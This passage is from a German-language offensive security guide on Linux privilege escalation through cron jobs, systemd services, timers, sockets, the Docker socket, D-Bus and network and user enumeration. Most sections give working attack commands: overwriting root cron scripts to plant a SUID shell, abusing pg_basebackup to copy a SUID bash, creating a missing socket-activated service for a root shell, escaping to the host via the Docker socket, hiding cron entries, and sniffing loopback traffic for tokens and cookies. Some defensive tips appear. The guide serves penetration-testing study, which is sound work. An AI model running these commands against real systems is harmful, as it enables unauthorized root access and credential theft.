  done < /var/www/app/log/application.log
  ```

- Sichere lokale Verhaltensprüfung für den Array-Index-Mechanismus (ohne privilegierten Prozess und ohne Dateiänderungen):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Verfolgen Sie das tatsächlich geplante Skript und den wörtlichen Eingabepfad, den es öffnet. Selbst wenn die Protokolldatei selbst nicht beschreibbar ist, kann ein Benutzer, der in ihr nicht mit dem Sticky-Bit geschütztes übergeordnetes Verzeichnis schreiben und es durchsuchen darf, möglicherweise ihren Verzeichniseintrag ersetzen; mit `namei -l` lassen sich diese Berechtigungen unterscheiden. Ein anderer beschreibbarer Protokollpfad, ein nicht lesbarer Scheduler oder ein Parser, der dieses Feld nie als Bash-Arithmetik auswertet, belegt diesen Angriffsweg nicht.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Cron-Skript überschreiben und Symlink

Wenn du **ein Cron-Skript ändern kannst** , das von root ausgeführt wird, kannst du dir sehr leicht eine Shell verschaffen:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Wenn das von root ausgeführte Skript ein **Verzeichnis verwendet, auf das du uneingeschränkten Zugriff hast**, könnte es nützlich sein, diesen Ordner zu löschen und **einen Symlink-Ordner zu einem anderen Verzeichnis anzulegen** , in dem ein von dir kontrolliertes Skript liegt.

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Symlink-Prüfung und sicherere Dateiverarbeitung

Wenn du privilegierte Skripte/Binärdateien überprüfst, die Dateien anhand ihres Pfads lesen oder schreiben, prüfe, wie mit Links umgegangen wird:

- `stat()` folgt einem Symlink und gibt die Metadaten des Ziels zurück.
- `lstat()` gibt die Metadaten des Links selbst zurück.
- `readlink -f` und `namei -l` helfen dabei, das endgültige Ziel aufzulösen und die Berechtigungen aller Pfadkomponenten anzuzeigen.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Für Verteidiger/Entwickler gehören zu sichereren Vorgehensweisen gegen Symlink-Tricks:

- `O_EXCL` mit `O_CREAT`: schlägt fehl, wenn der Pfad bereits existiert (verhindert vorab angelegte Links/Dateien von Angreifern).
- `openat()`: relativ zu einem vertrauenswürdigen Verzeichnis-Dateideskriptor arbeiten.
- `mkstemp()`: temporäre Dateien atomar mit sicheren Berechtigungen erstellen.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Benutzerdefinierte signierte Cron-Binärdateien mit beschreibbaren Nutzdaten
Ein gewöhnlicher Benutzer, der die konkrete Binärdatei schreiben kann, die von einem Cron-Job mit Root-Rechten ausgeführt wird, kann möglicherweise eine Privilegiengrenze überschreiten. Eine benutzerdefinierte Signaturprüfung kann jedoch einen nicht signierten Ersatz zurückweisen. Im dokumentierten Fall hatte die root-eigene ELF-Datei den Modus `0760`, wodurch ein Mitglied ihrer Gruppe sie schreiben konnte, während der Eigentümer root sie ausführen konnte. Ein sichtbarer Prozess-Trace zeigte, dass `objcopy` `.text_sig` extrahierte, bevor der Job die Binärdatei ausführte; das vollständige Prüferskript war nicht lesbar.<sup>[[2]](#references)</sup>

Der erfolgreiche Ersatz wurde mit durchgesickertem privatem Signaturmaterial und einem ELF-Signierer signiert. Die [Formatdokumentation](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) beschreibt einen Signaturabschnitt, der aus `.text` der ausführbaren Datei abgeleitet wird. Es ist nicht belegt, dass das bloße Hinzufügen eines Zertifikats oder einer übereinstimmenden Zeichenfolge zu `.text_sig` ausreicht, um die nicht einsehbare Prüfroutine zufriedenzustellen. Prüfe den tatsächlich geplanten Pfad, die effektiven Schreibrechte, den Aufruf mit Root-Rechten und die Richtlinien der Prüfroutine, bevor du zu dem Schluss kommst, dass eine beschreibbare signierte Binärdatei ausnutzbar ist. Ein `.text_sig`-Abschnitt ist für sich genommen lediglich ein Hinweis für die Überprüfung.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Häufig ausgeführte Cron-Jobs

Du kannst die Prozesse überwachen, um nach Prozessen zu suchen, die jede 1, 2 oder 5 Minuten ausgeführt werden. Vielleicht kannst du das ausnutzen, um deine Rechte auszuweiten.

Um beispielsweise **eine Minute lang alle 0,1 s zu überwachen**, **nach den am seltensten ausgeführten Befehlen zu sortieren** und die am häufigsten ausgeführten Befehle zu löschen, kannst du Folgendes tun:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Du kannst auch** [**pspy**](https://github.com/DominicBreuker/pspy/releases) verwenden (damit werden alle gestarteten Prozesse überwacht und aufgelistet).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Root-Backups, die vom Angreifer gesetzte Modusbits beibehalten (pg_basebackup)

Wenn ein Root-eigener Cronjob `pg_basebackup` (oder eine beliebige rekursive Kopie) auf ein Datenbankverzeichnis anwendet, in das du schreiben kannst, kannst du eine **SUID/SGID-Binärdatei** platzieren, die mit denselben Modusbits als **root:root** in die Backup-Ausgabe kopiert wird.<sup>[[26]](#references)</sup>

Typischer Ablauf zur Entdeckung (als Datenbankbenutzer mit geringen Rechten):
- Verwende `pspy`, um einen Root-Cronjob zu entdecken, der etwa Folgendes jede Minute aufruft:`/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/`
- Stelle sicher, dass der Quell-Cluster (z. B. `/var/lib/postgresql/14/main`) für dich beschreibbar ist und das Ziel (`/opt/backups/current`) nach Ausführung des Jobs Root gehört.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Das funktioniert, weil `pg_basebackup` beim Kopieren des Clusters die Dateimodusbits beibehält; wird der Befehl als Root aufgerufen, übernehmen die Zieldateien sowohl den **Root-Eigentümer als auch die vom Angreifer gewählten SUID/SGID-Bits**. Jede ähnliche privilegierte Backup- oder Kopierroutine, die Berechtigungen beibehält und an einen ausführbaren Speicherort schreibt, ist verwundbar.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Unsichtbare Cronjobs

Es ist möglich, einen Cronjob zu erstellen, indem man **nach einem Kommentar ein Wagenrücklaufzeichen einfügt** (ohne Zeilenumbruchzeichen); der Cronjob wird trotzdem ausgeführt. Beispiel (achte auf das Wagenrücklaufzeichen):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Um solche versteckten Einträge zu erkennen, untersuche Cron-Dateien mit Werkzeugen, die Steuerzeichen anzeigen:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Dienste

### <span class="translation-source-anchor" id="writable-service-files"></span>Beschreibbare _.service_ -Dateien

Prüfe, ob du eine beliebige `.service`-Datei beschreiben kannst. Falls ja, **könntest du sie ändern** , sodass sie **führt** deine **Hintertür aus, wenn** der Dienst **gestartet** wird, **neu gestartet** oder **gestoppt** wird (möglicherweise musst du warten, bis der Rechner neu gestartet wird).\
Erstelle zum Beispiel deine Hintertür in der .service-Datei mit **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Beschreibbare Dienst-Binärdateien

Beachte: Wenn du **Schreibberechtigungen für Binärdateien hast, die von Diensten ausgeführt werden**, kannst du sie durch Hintertüren ersetzen. Werden die Dienste dann erneut ausgeführt, werden die Hintertüren gestartet.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd-PATH – Relative Pfade

Den von **systemd** verwendeten PATH kannst du mit folgendem Befehl anzeigen:

```bash
systemctl show-environment
```

Wenn du feststellst, dass du in einen der PATH-Ordner **schreiben** kannst, kannst du möglicherweise deine **Rechte ausweiten**. Suche nach **relativen Pfaden in Dienstkonfigurationsdateien** , zum Beispiel:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Erstelle dann in dem beschreibbaren systemd-PATH-Ordner eine **ausführbare Datei** mit **demselben Namen wie die Binärdatei des relativen Pfads** . Wird der Dienst aufgefordert, die verwundbare Aktion auszuführen (**Start**, **Stopp**, **Neuladen**), wird deine **Hintertür ausgeführt** (Benutzer ohne besondere Rechte können Dienste normalerweise nicht starten oder stoppen; prüfe aber, ob du `sudo -l` verwenden kannst).

**Weitere Informationen zu Diensten findest du unter `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Timer**

**Timer** sind systemd-Unit-Dateien, deren Name auf `**.timer**` endet und die `**.service**`-Dateien oder Ereignisse steuern. **Timer** können als Alternative zu Cron verwendet werden, da sie die Ausführung zu Kalenderzeitpunkten und in festen Zeitabständen unterstützen und asynchron ausgeführt werden können.

Alle Timer lassen sich mit folgendem Befehl auflisten:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Beschreibbare Timer

Wenn du einen Timer ändern kannst, kannst du ihn dazu bringen, bestimmte systemd.unit-Objekte auszuführen (wie einen `.service` oder ein `.target`).

```bash
Unit=backdoor.service
```

In der Dokumentation kannst du nachlesen, was die Unit ist:

> Die Unit, die aktiviert wird, wenn dieser Timer abläuft. Das Argument ist ein Unit-Name, dessen Endung nicht „.timer“ lautet. Ist dieser Wert nicht angegeben, wird standardmäßig ein Dienst verwendet, der denselben Namen wie die Timer-Unit trägt, jedoch ohne die Endung. (Siehe oben.) Es wird empfohlen, dass der Name der aktivierten Unit und der Name der Timer-Unit bis auf die Endung identisch sind.

Um diese Berechtigung auszunutzen, musst du daher:

- Eine systemd-Unit finden (wie einen `.service`), die eine **beschreibbare Binärdatei ausführt**
- Eine systemd-Unit finden, die einen **relativen Pfad ausführt** , und **Schreibrechte** auf den **systemd-PATH** haben (um dich als diese ausführbare Datei auszugeben).

**Weitere Informationen zu Timern findest du unter `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Timer aktivieren**

Um einen Timer zu aktivieren, benötigst du Root-Rechte und musst Folgendes ausführen:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Beachte, dass der **Timer** durch das Erstellen eines Symlinks auf `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer` **aktiviert** wird.

## Sockets

Unix-Domain-Sockets (UDS) ermöglichen die **Kommunikation zwischen Prozessen** auf demselben oder auf verschiedenen Rechnern innerhalb von Client-Server-Modellen. Sie nutzen standardmäßige Unix-Deskriptordateien zur Kommunikation zwischen Rechnern und werden mithilfe von `.socket`-Dateien eingerichtet.<sup>[[14]](#references)</sup>

Sockets lassen sich mithilfe von `.socket`-Dateien konfigurieren.

**Weitere Informationen zu Sockets findest du unter `man systemd.socket`.** In dieser Datei lassen sich mehrere interessante Parameter konfigurieren:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Diese Optionen unterscheiden sich, dienen aber zusammengefasst dazu, **anzugeben, wo der Socket auf Verbindungen wartet** (Pfad der AF_UNIX-Socket-Datei, IPv4/6-Adresse und/oder Portnummer, an der gelauscht werden soll usw.).
- `Accept`: Erwartet einen booleschen Wert. Ist er **wahr**, wird für jede eingehende Verbindung eine **Service-Instanz gestartet** , und ihr wird nur der Verbindungssocket übergeben. Ist er **falsch**, werden alle lauschenden Sockets selbst an die **gestartete Service-Unit übergeben**, und für alle Verbindungen wird nur eine Service-Unit gestartet. Dieser Wert wird bei Datagramm-Sockets und FIFOs ignoriert, da eine einzelne Service-Unit den gesamten eingehenden Datenverkehr immer verarbeitet. **Der Standardwert ist false**. Aus Leistungsgründen wird empfohlen, neue Daemons nur so zu schreiben, dass sie für `Accept=no` geeignet sind.
- `ExecStartPre`, `ExecStartPost`: Erwartet eine oder mehrere Befehlszeilen, die ausgeführt werden, **bevor** beziehungsweise **nachdem** die lauschenden **Sockets**/FIFOs **erstellt** und gebunden wurden. Das erste Token der Befehlszeile muss ein absoluter Dateiname sein, auf den die Argumente für den Prozess folgen.
- `ExecStopPre`, `ExecStopPost`: Zusätzliche **Befehle** , die **vor** oder **nach dem Schließen** der Listening- **Sockets**/FIFOs werden jeweils **geschlossen** und entfernt.
- `Service`: Gibt den Namen der **Service** -Unit an, die bei **eingehendem Datenverkehr** **aktiviert werden soll**. Diese Einstellung ist nur für Sockets mit Accept=no zulässig. Standardmäßig wird der Service mit demselben Namen wie der Socket verwendet (wobei das Suffix ersetzt wird). In den meisten Fällen sollte diese Option nicht erforderlich sein.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Beschreibbare .socket-Dateien

Wenn Sie eine **beschreibbare** `.socket`-Datei finden, können Sie am Anfang des Abschnitts `[Socket]` etwas wie `ExecStartPre=/home/kali/sys/backdoor` **hinzufügen** . Die Hintertür wird dann ausgeführt, bevor der Socket erstellt wird. Daher müssen Sie **wahrscheinlich warten, bis der Rechner neu gestartet wird.**\
_Beachten Sie, dass das System diese Socket-Dateikonfiguration verwenden muss, sonst wird die Hintertür nicht ausgeführt._

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Socket-Aktivierung + beschreibbarer Unit-Pfad (fehlenden Service erstellen)

Eine weitere Fehlkonfiguration mit schwerwiegenden Auswirkungen ist:

- eine Socket-Unit mit `Accept=no` und `Service=<name>.service`
- die referenzierte Service-Unit fehlt
- ein Angreifer kann in `/etc/systemd/system` (oder einen anderen Unit-Suchpfad) schreiben

In diesem Fall kann der Angreifer `<name>.service` erstellen und dann Datenverkehr an den Socket senden, sodass systemd den neuen Service als Root lädt und ausführt.

Schneller Ablauf:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Beschreibbare Sockets

Wenn Sie **einen beschreibbaren Socket finden** (_hier geht es um Unix-Sockets und nicht um die Konfigurationsdateien `.socket`_), können Sie **mit diesem Socket kommunizieren** und möglicherweise eine Sicherheitslücke ausnutzen.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Unix-Sockets aufzählen

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Rohe Verbindung

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Beispiel für die Ausnutzung:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### HTTP-Sockets

Beachten Sie, dass möglicherweise einige **Sockets auf HTTP** -Anfragen warten (_ich meine nicht .socket-Dateien, sondern Dateien, die als Unix-Sockets fungieren_). Das können Sie folgendermaßen überprüfen:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Wenn der Socket auf eine HTTP-Anfrage **antwortet** , können Sie mit ihm **kommunizieren** und möglicherweise eine Sicherheitslücke **ausnutzen**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Beschreibbarer Docker-Socket

Der Docker-Socket, der häufig unter `/var/run/docker.sock` zu finden ist, ist eine kritische Datei, die geschützt werden sollte. Standardmäßig ist der Socket für den Benutzer `root` und Mitglieder der Gruppe `docker` beschreibbar. Schreibzugriff auf diesen Socket kann zu einer Rechteausweitung führen. Hier wird erläutert, wie das funktioniert und welche Alternativen es gibt, falls die Docker-CLI nicht verfügbar ist.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Rechteausweitung mit der Docker-CLI**

Wenn du Schreibzugriff auf den Docker-Socket hast, kannst du mit den folgenden Befehlen deine Rechte ausweiten:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Mit diesen Befehlen kannst du einen Container mit Root-Zugriff auf das Dateisystem des Hosts ausführen.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Direkte Verwendung der Docker-API**

Wenn die Docker-CLI nicht verfügbar ist, lässt sich der Docker-Socket dennoch über rohe HTTP-Anfragen über den Unix-Socket missbrauchen. Der zuverlässigste Ablauf ist:

- einen dauerhaften Hilfscontainer erstellen und das Root-Verzeichnis des Hosts darin einbinden
- ihn starten
- eine `exec`-Instanz innerhalb dieses Hilfscontainers erstellen
- die `exec`-Instanz starten und die Ausgabe über die API auslesen

**Docker-Images auflisten**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Einen Hilfscontainer erstellen und starten**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Eine exec-Instanz erstellen**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Die exec-Instanz starten und die Ausgabe auslesen**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Dieses Vorgehen ist in der Regel zuverlässiger, als `attach` manuell mit `socat` oder `nc -U` zu steuern. Sobald du einen Hilfscontainer mit `/:/host` erstellen kannst, kannst du zusätzliche `exec`-Instanzen verwenden, um Dateien wie `/host/root/...` auszulesen, SSH-Schlüssel unter `/host/root/.ssh` hinzuzufügen oder Startdateien des Hosts zu ändern.

### <span class="translation-source-anchor" id="others"></span>Weitere

Beachte, dass du, wenn du Schreibrechte auf den Docker-Socket hast, weil du **Mitglied der Gruppe `docker` bist** , [**mehr Möglichkeiten zur Rechteausweitung hast**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Wenn die [**Docker-API an einem Port lauscht** , kannst du sie ebenfalls kompromittieren](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Weitere **Möglichkeiten, aus Containern auszubrechen oder Container-Runtimes zur Rechteausweitung zu missbrauchen** findest du unter:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Rechteausweitung mit Containerd (ctr)

Wenn du feststellst, dass du den Befehl **`ctr`** verwenden kannst, lies die folgende Seite, denn **du kannst ihn möglicherweise zur Rechteausweitung missbrauchen**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>**Rechteausweitung mit RunC**

Wenn Sie feststellen, dass Sie den Befehl **`runc`** verwenden können, lesen Sie die folgende Seite, da **Sie ihn möglicherweise zur Rechteausweitung missbrauchen können**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus ist ein ausgefeiltes **Interprozesskommunikationssystem (IPC)** , das Anwendungen eine effiziente Interaktion und den Datenaustausch ermöglicht. Es wurde für moderne Linux-Systeme entwickelt und bietet ein robustes Framework für verschiedene Formen der Anwendungskommunikation.<sup>[[16]](#references)</sup>

Das System ist vielseitig und unterstützt grundlegende IPC, die den Datenaustausch zwischen Prozessen verbessert – ähnlich wie **erweiterte UNIX-Domain-Sockets**. Darüber hinaus unterstützt es die Verbreitung von Ereignissen oder Signalen und ermöglicht so eine nahtlose Integration von Systemkomponenten. Beispielsweise kann ein Signal eines Bluetooth-Daemons über einen eingehenden Anruf einen Musikplayer dazu veranlassen, die Wiedergabe stummzuschalten und so die Benutzerfreundlichkeit zu verbessern. Zusätzlich unterstützt D-Bus ein Remote-Objektsystem, das Dienstanforderungen und Methodenaufrufe zwischen Anwendungen vereinfacht und traditionell komplexe Abläufe optimiert.

D-Bus arbeitet nach einem **Erlaubnis-/Verweigerungsmodell** und verwaltet Nachrichtenberechtigungen (Methodenaufrufe, Signalaussendungen usw.) auf Grundlage der Gesamtwirkung zutreffender Richtlinienregeln. Diese Richtlinien legen fest, welche Interaktionen mit dem Bus zulässig sind, und können durch den Missbrauch dieser Berechtigungen möglicherweise eine Rechteausweitung ermöglichen.

Ein Beispiel für eine solche Richtlinie in `/etc/dbus-1/system.d/wpa_supplicant.conf` ist angegeben. Sie beschreibt die Berechtigungen des Root-Benutzers, Eigentümer von `fi.w1.wpa_supplicant1` zu sein sowie Nachrichten an diesen zu senden und von ihm zu empfangen.

Richtlinien ohne festgelegten Benutzer oder Gruppe gelten universell, während Richtlinien im „default“-Kontext für alle Fälle gelten, die nicht durch andere spezifische Richtlinien abgedeckt sind.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Hier erfahren Sie, wie Sie eine D-Bus-Kommunikation enumerieren und ausnutzen können:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Netzwerk**

Es ist immer interessant, das Netzwerk zu enumerieren und die Position des Rechners zu ermitteln.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Allgemeine Enumeration

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Wenn ein aktiver Eintrag in `/etc/inetd.conf` GNU Inetutils `telnetd` als Root ausführt, überprüfen Sie die konfigurierte Binärversion und den lokalen Listener – auch wenn der Port nur an die Loopback-Schnittstelle gebunden ist. GNU Inetutils 1.9.3 bis 2.7 enthielt eine [Telnet-Authentifizierungsumgehung](https://seclists.org/oss-sec/2026/q1/89), bei der das vom Client übermittelte `USER` an `login -f` weitergegeben wurde (CVE-2026-24061). Ein Prozess oder eine Versionszeichenfolge ist ein Hinweis; bestätigen Sie den Patch-Status des Herstellers und prüfen Sie den tatsächlichen Daemon, bevor Sie von einer Sicherheitslücke ausgehen. Weitere Einzelheiten enthält der [Telnet-Leitfaden](../../../network-services-pentesting/pentesting-telnet.md).

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Schnelle Ersteinschätzung zur Filterung ausgehender Verbindungen

Wenn der Host Befehle ausführen kann, Rückverbindungen jedoch fehlschlagen, grenzen Sie DNS-, Transport-, Proxy- und Routenfilterung zügig voneinander ab:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Offene Ports

Überprüfen Sie stets die auf dem Rechner ausgeführten Netzwerkdienste, mit denen Sie vor dem Zugriff auf den Rechner nicht interagieren konnten:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Ordnen Sie Listener anhand ihrer Bind-Adresse ein:

- `0.0.0.0` / `[::]`: auf allen lokalen Schnittstellen erreichbar.
- `127.0.0.1` / `::1`: nur lokal erreichbar (gute Kandidaten für Tunnel/Weiterleitungen).
- Bestimmte interne IPs (z. B. `10.x`, `172.16/12`, `192.168.x`, `fe80::`): sind normalerweise nur aus internen Segmenten erreichbar.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Workflow zur Analyse nur lokal erreichbarer Dienste

Wenn du einen Host kompromittierst, sind Dienste, die an `127.0.0.1` gebunden sind, oft erstmals von deiner Shell aus erreichbar. Ein schneller lokaler Workflow sieht so aus:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>LinPEAS als Netzwerkscanner (nur Netzwerkmodus)

Neben lokalen PE-Prüfungen kann linPEAS auch als spezialisierter Netzwerkscanner ausgeführt werden. Es verwendet verfügbare Binärdateien in `$PATH` (typischerweise `fping`, `ping`, `nc`, `ncat`) und installiert keine Tools.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Wenn du `-d`, `-p` oder `-i` ohne `-t` übergibst, verhält sich linPEAS wie ein reiner Netzwerkscanner (die übrigen Prüfungen zur Rechteausweitung werden übersprungen).

### <span class="translation-source-anchor" id="sniffing"></span>Mitschnüffeln

Prüfe, ob du den Datenverkehr mitschneiden kannst. Wenn ja, kannst du möglicherweise Zugangsdaten abgreifen.

```
timeout 1 tcpdump
```

Schnelle praktische Prüfungen:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

Loopback (`lo`) ist bei der Post-Exploitation besonders wertvoll, da viele nur intern erreichbare Dienste dort Token/Cookies/Zugangsdaten offenlegen:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Jetzt mitschneiden, später auswerten:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Benutzer

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Allgemeine Aufzählung

Prüfe, **wer** du bist, welche **Berechtigungen** du hast, welche **Benutzer** auf dem System vorhanden sind, welche sich **anmelden** können und welche **Root-Berechtigungen haben:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
